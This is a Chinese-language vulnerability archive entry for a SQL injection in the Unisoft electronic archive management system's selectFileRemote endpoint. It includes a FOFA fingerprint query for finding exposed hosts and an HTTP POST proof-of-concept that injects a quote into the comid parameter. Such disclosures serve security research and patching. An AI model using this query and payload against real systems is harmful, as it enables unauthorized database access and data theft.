---
title: 紫光电子档案管理系统selectFileRemote存在SQL注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: 紫光
product: 紫光电子档案管理系统
published: '2024-09-03'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8127.html
biupoc_url: https://poc.biu.life/ti/hGPyNh_yyF59OkfUFafjeHkHMG0EJa-XGqnHToBvyyTjQLDfdwXUrq71Gxr6_RPOXZcImHIa02Ic9d94xIcOlIOU1RZMhOk2xxJbbIaat9DZkPmxirvgyU0fgPbfjg
references: []
---

# 紫光电子档案管理系统selectFileRemote存在SQL注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/hGPyNh_yyF59OkfUFafjeHkHMG0EJa-XGqnHToBvyyTjQLDfdwXUrq71Gxr6_RPOXZcImHIa02Ic9d94xIcOlIOU1RZMhOk2xxJbbIaat9DZkPmxirvgyU0fgPbfjg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：紫光电子档案管理系统
- **收录日期**：2024-09-03
- **PoC 状态**：Public

## 描述

紫光软件系统有限公司（以下简称“紫光软件”）是中国领先的行业解决方案和IT服务提供商，成立于2001年7月25日，是紫光股份有限公司的全资子公司，紫光集团云网板块中的重要组成，业务涵盖软件与技术开发、数字化战略咨询与顶层设计、数字化平台集成与运营，致力于为行业数字化转型提供可持续发展动力。紫光档案管理系统存在selectFileRemote泄露漏洞。

## PoC

```http
# 紫光电子档案管理系统selectFileRemote存在SQL注入漏洞



紫光电子档案管理系统selectFileRemote存在SQL注入漏洞，允许攻击者通过恶意构造的SQL语句操控数据库，从而导致数据泄露、篡改或破坏，严重威胁系统安全。



## fofa



```javascript

body="www.unissoft.com"

```



## poc



```javascript

POST /Archive/ErecordManage/selectFileRemote HTTP/1.1

Host: {{Hostname}}

Accept: */* Accept-Encoding: gzip, deflate

Connection: close

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/112.0.0.0 Safari/537.36

Content-Type: application/x-www-form-urlencoded



userID=admin&fondsid=1&comid=1'

```
```

独立文件：[`pocs/2024/2024_紫光电子档案管理系统selectfileremote存在sql注入漏洞.http`](../../pocs/2024/2024_紫光电子档案管理系统selectfileremote存在sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-8127.html
- 无
